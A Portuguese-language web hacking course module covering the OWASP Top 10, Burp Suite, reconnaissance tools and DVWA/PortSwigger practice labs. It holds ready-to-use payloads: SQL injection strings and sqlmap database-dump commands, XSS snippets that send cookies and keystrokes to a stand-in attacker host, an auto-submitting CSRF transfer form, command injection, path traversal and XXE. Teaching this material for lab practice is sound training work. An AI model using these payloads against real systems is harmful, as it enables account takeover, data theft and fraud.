# Módulo 04 — Web Hacking

> A maioria dos sistemas modernos é acessível via web. Entender como atacar aplicações web é a habilidade mais requisitada em bug bounty e pentests corporativos.

---

## Objetivo do Módulo

Ao final deste módulo, você será capaz de:

- Identificar e explorar as vulnerabilidades do OWASP Top 10
- Usar o Burp Suite como proxy de intercepção e ferramenta de ataque
- Executar ataques de SQL Injection, XSS, CSRF e outros
- Fazer reconhecimento de aplicações web
- Praticar em ambientes controlados (DVWA, PortSwigger Labs)

---

## Conteúdos

### 1. Como Aplicações Web Funcionam (Revisão)

```
Navegador → DNS → TCP/TLS → HTTP Request → Servidor Web
                                               ↓
                                         App Server (PHP/Node/Python)
                                               ↓
                                         Banco de Dados (MySQL/Postgres)
                                               ↓
                                         HTTP Response → Navegador
```

#### Tecnologias Comuns (Identifique no Reconhecimento)
| Camada | Tecnologias |
|--------|------------|
| Frontend | HTML, CSS, JavaScript, React, Angular |
| Backend | PHP, Python/Django, Node.js, Java/Spring, Ruby on Rails |
| Banco de Dados | MySQL, PostgreSQL, MongoDB, SQLite, MSSQL |
| Servidor Web | Apache, Nginx, IIS |
| CMS | WordPress, Joomla, Drupal |

#### Como Identificar a Stack
```bash
# Via headers HTTP
curl -I https://alvo.com

# Ferramentas de fingerprinting
whatweb https://alvo.com
wappalyzer (extensão do navegador)
```

---

### 2. OWASP Top 10 (2021)

O OWASP Top 10 é a lista das 10 categorias de vulnerabilidades mais críticas em aplicações web.

| # | Vulnerabilidade | Impacto |
|---|-----------------|---------|
| A01 | Broken Access Control | Acesso não autorizado a dados/funções |
| A02 | Cryptographic Failures | Exposição de dados sensíveis |
| A03 | Injection (SQLi, etc.) | Controle do banco ou servidor |
| A04 | Insecure Design | Falhas arquiteturais |
| A05 | Security Misconfiguration | Configurações padrão ou erradas |
| A06 | Vulnerable Components | Dependências desatualizadas |
| A07 | Authentication Failures | Bypass de login |
| A08 | Software/Data Integrity Failures | Atualizações maliciosas |
| A09 | Logging/Monitoring Failures | Ataques não detectados |
| A10 | Server-Side Request Forgery (SSRF) | Acesso a serviços internos |

---

### 3. SQL Injection (SQLi)

**A vulnerabilidade mais clássica e ainda extremamente prevalente.**

#### Como Funciona
```
Consulta legítima:
SELECT * FROM usuarios WHERE usuario='admin' AND senha='123456'

Entrada maliciosa: admin' OR '1'='1
SELECT * FROM usuarios WHERE usuario='admin' OR '1'='1' --' AND senha='...'

Resultado: retorna todos os usuários, bypassando a autenticação!
```

#### Tipos de SQLi
| Tipo | Descrição | Quando Usar |
|------|-----------|-------------|
| **In-band (Classic)** | Resultado aparece na resposta | Quando erros ou dados são exibidos |
| **UNION-based** | Usa UNION para extrair dados | Quando sabe o número de colunas |
| **Error-based** | Força erros com informações | Erros SQL visíveis na página |
| **Blind Boolean** | Pergunta verdadeiro/falso | Sem dados na resposta, mas comportamento muda |
| **Blind Time-based** | Mede tempo de resposta | Quando nenhuma resposta visível |
| **Out-of-band** | Via DNS/HTTP externo | Casos especiais |

#### Payloads Essenciais para Testar
```sql
-- Testes iniciais (em campos de formulário e parâmetros URL)
'
''
`
')
"))
' OR '1'='1
' OR '1'='1'--
' OR '1'='1'/*
admin'--
admin'#

-- UNION (descobrir número de colunas)
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--    ← Se der erro, tem 2 colunas

-- UNION para extrair dados (MySQL)
' UNION SELECT NULL, NULL--
' UNION SELECT username, password FROM users--

-- Banco de dados atual
' UNION SELECT database(), NULL--

-- Listar tabelas
' UNION SELECT table_name, NULL FROM information_schema.tables WHERE table_schema=database()--

-- Time-based (MySQL)
' AND SLEEP(5)--
' AND IF(1=1, SLEEP(5), 0)--
```

#### SQLMap — Automação
```bash
# Teste básico
sqlmap -u "http://alvo.com/page?id=1"

# Com cookie de sessão
sqlmap -u "http://alvo.com/page?id=1" --cookie="sessao=abc123"

# Em formulário POST
sqlmap -u "http://alvo.com/login" --data="user=admin&pass=123"

# Dump completo do banco
sqlmap -u "http://alvo.com/?id=1" --dbs           # Lista bancos
sqlmap -u "http://alvo.com/?id=1" -D dbname --tables   # Lista tabelas
sqlmap -u "http://alvo.com/?id=1" -D dbname -T users --dump  # Extrai dados
```

---

### 4. Cross-Site Scripting (XSS)

XSS permite que um atacante injete scripts JavaScript maliciosos em páginas vistas por outros usuários.

#### Tipos de XSS
| Tipo | Persiste? | Onde fica |
|------|-----------|----------|
| **Reflected** | Não | Retorna na mesma resposta |
| **Stored (Persistent)** | Sim | Salvo no servidor/banco |
| **DOM-based** | Não | Manipulação do DOM no cliente |

#### Payloads para Testar
```html
<!-- Básico — se aparecer um alert, há XSS -->
<script>alert(1)</script>
<script>alert('XSS')</script>

<!-- Burlar filtros -->
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<iframe src="javascript:alert(1)">
"><script>alert(1)</script>
';alert(1)//

<!-- Roubo de cookies (impacto real) -->
<script>document.location='http://atacante.com/?c='+document.cookie</script>

<!-- Keylogger -->
<script>
document.addEventListener('keypress', function(e) {
    fetch('http://atacante.com/log?k=' + e.key);
});
</script>
```

#### Impactos do XSS
- Roubo de cookies de sessão → sequestro de conta
- Redirecionamento para sites maliciosos (phishing)
- Defacement (modificar a aparência do site)
- Instalação de miners de criptomoeda
- Execução de ações em nome da vítima

---

### 5. Cross-Site Request Forgery (CSRF)

CSRF engana o navegador da vítima para fazer requisições não autorizadas em um site onde está autenticada.

#### Como Funciona
```html
<!-- Atacante hospeda esta página -->
<!-- Vítima, autenticada no banco, acessa e transfere dinheiro sem saber -->
<html>
  <body onload="document.forms[0].submit()">
    <form action="https://banco.com/transferir" method="POST">
      <input type="hidden" name="para" value="atacante">
      <input type="hidden" name="valor" value="10000">
    </form>
  </body>
</html>
```

#### Proteção Contra CSRF
- **CSRF Token:** Token único por sessão incluído em formulários
- **SameSite Cookie:** Cookie não enviado em requisições cross-origin
- **Verificação de Origin/Referer**

---

### 6. Broken Access Control

Falhas de controle de acesso permitem que usuários acessem recursos além de suas permissões.

#### Técnicas
```
# IDOR — Insecure Direct Object Reference
# URL: /minha-conta?id=123
# Trocar para: /minha-conta?id=124  ← Acessa conta de outro usuário

# Privilege Escalation via parâmetro
POST /perfil/atualizar
{"nome": "João", "role": "admin"}   ← Adicionando role manualmente

# Acessar endpoint de admin diretamente
/admin
/admin/users
/dashboard/admin
/api/v1/admin/users
```

---

### 7. Burp Suite — A Ferramenta de Web Hacking

Burp Suite é um proxy HTTP que intercepta, modifica e repete requisições entre o navegador e o servidor.

#### Instalação
```bash
# Kali já vem com Burp Suite Community
burpsuite &

# Ou baixar em:
# https://portswigger.net/burp/communitydownload
```

#### Configuração Inicial
1. **Configurar Proxy no Navegador:**
   - Firefox → Configurações → Proxy Manual
   - HTTP: `127.0.0.1` Porta: `8080`

2. **Instalar Certificado SSL:**
   - Acesse `http://burp` no navegador
   - Baixe e instale o certificado CA

#### Funcionalidades Principais
| Módulo | Função |
|--------|--------|
| **Proxy** | Interceptar e modificar requisições em tempo real |
| **Repeater** | Reenviar requisições modificadas manualmente |
| **Intruder** | Automatizar ataques (brute force, fuzzing) |
| **Scanner** (Pro) | Varredura automática de vulnerabilidades |
| **Decoder** | Codificar/decodificar URL, Base64, HTML, etc. |
| **Comparer** | Comparar respostas |

#### Fluxo de Trabalho com Burp
```
1. Interceptar requisição no Proxy
2. Analisar parâmetros (GET, POST, cookies, headers)
3. Enviar para o Repeater (Ctrl+R)
4. Modificar parâmetros e testar manualmente
5. Se precisar de força bruta → Intruder
6. Analisar diferenças nas respostas
```

---

### 8. Reconhecimento de Aplicações Web

Antes de atacar, reconheça o alvo.

#### Ferramentas de Reconhecimento
```bash
# Enumeração de subdomínios
sublist3r -d alvo.com
amass enum -d alvo.com
subfinder -d alvo.com

# Descoberta de diretórios e arquivos
gobuster dir -u https://alvo.com -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
ffuf -w wordlist.txt -u https://alvo.com/FUZZ
dirb https://alvo.com

# Fingerprinting
whatweb https://alvo.com
wafw00f https://alvo.com       # Detecta WAF

# Scan de vulnerabilidades web
nikto -h https://alvo.com

# Enumeração de parâmetros
paramspider -d alvo.com
```

#### Arquivos Sensíveis para Buscar
```
robots.txt          ← Lista o que não deve ser indexado (dicas valiosas!)
sitemap.xml         ← Mapa do site
/.git/              ← Repositório Git exposto
/.env               ← Variáveis de ambiente com senhas
/backup.zip         ← Backups
/admin              ← Painel administrativo
/phpinfo.php        ← Informações do PHP
/wp-admin           ← WordPress admin
/wp-config.php      ← Config do WordPress com senhas
```

---

### 9. Outros Ataques Importantes

#### Command Injection
```
Vulnerável: ping <input_do_usuario>
Payload: 8.8.8.8; whoami
Resultado: executa ping E whoami no servidor
```

#### Path Traversal / LFI (Local File Inclusion)
```
URL: /download?file=relatorio.pdf
Payload: /download?file=../../../../etc/passwd
Resultado: lê o arquivo de senhas do servidor
```

#### Server-Side Template Injection (SSTI)
```
Entrada: {{7*7}}
Se retornar 49 → há SSTI → pode levar a RCE (Remote Code Execution)
```

#### XXE (XML External Entity)
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root><data>&xxe;</data></root>
```

---

## Ambiente de Prática

### DVWA (Damn Vulnerable Web Application)
```bash
# Via Docker
docker run --rm -it -p 80:80 vulnerables/web-dvwa

# Acessar: http://localhost
# Login: admin / password
```

### WebGoat (OWASP)
```bash
docker run -p 8080:8080 -t webgoat/goat-and-wolf
# Acessar: http://localhost:8080/WebGoat
```

### PortSwigger Web Security Academy
- **100% gratuito** e o melhor recurso de web hacking
- [portswigger.net/web-security](https://portswigger.net/web-security)
- Tem labs para cada vulnerabilidade

---

## Exercícios Práticos

- [ ] **Exercício 1:** Configure o DVWA no Docker e complete todos os desafios de SQL Injection nos níveis Low e Medium
- [ ] **Exercício 2:** No PortSwigger Academy, complete os 5 primeiros labs de SQL Injection
- [ ] **Exercício 3:** Configure o Burp Suite e use-o para interceptar e modificar uma requisição POST do DVWA
- [ ] **Exercício 4:** No DVWA, explore o módulo de XSS (Stored e Reflected) e demonstre o roubo de cookies
- [ ] **Exercício 5:** Complete o room [**OWASP Top 10** no TryHackMe](https://tryhackme.com/room/owasptop10)
- [ ] **Exercício 6:** Use o Nikto para escanear o DVWA e analise o relatório

---

## Checklist de Progresso

- [ ] Explico todas as 10 categorias do OWASP Top 10
- [ ] Executo SQL Injection manual e com SQLMap
- [ ] Identifico e exploro XSS Reflected e Stored
- [ ] Uso o Burp Suite para interceptar e modificar requisições
- [ ] Faço reconhecimento completo de uma aplicação (dirs, tecnologias, parâmetros)
- [ ] Completo labs do PortSwigger Web Security Academy
- [ ] Entendo Command Injection, LFI e Path Traversal

---

## Recursos

| Recurso | Tipo | Link |
|--------|------|------|
| PortSwigger Web Security Academy | Labs gratuitos | [portswigger.net/web-security](https://portswigger.net/web-security) |
| OWASP Top 10 Oficial | Documentação | [owasp.org/Top10](https://owasp.org/www-project-top-ten/) |
| TryHackMe: Jr Penetration Tester | Trilha | [tryhackme.com](https://tryhackme.com/path/outline/jrpenetrationtester) |
| HackTheBox Web Challenges | Prática | [hackthebox.com](https://www.hackthebox.com) |
| DVWA | Lab local | [dvwa.co.uk](https://dvwa.co.uk) |
| The Web Application Hacker's Handbook | Livro | Referência clássica |

---

**Módulo anterior:** [03 - Programação](../03-programacao/README.md) | **Próximo módulo:** [05 - Sistemas](../05-sistemas/README.md)
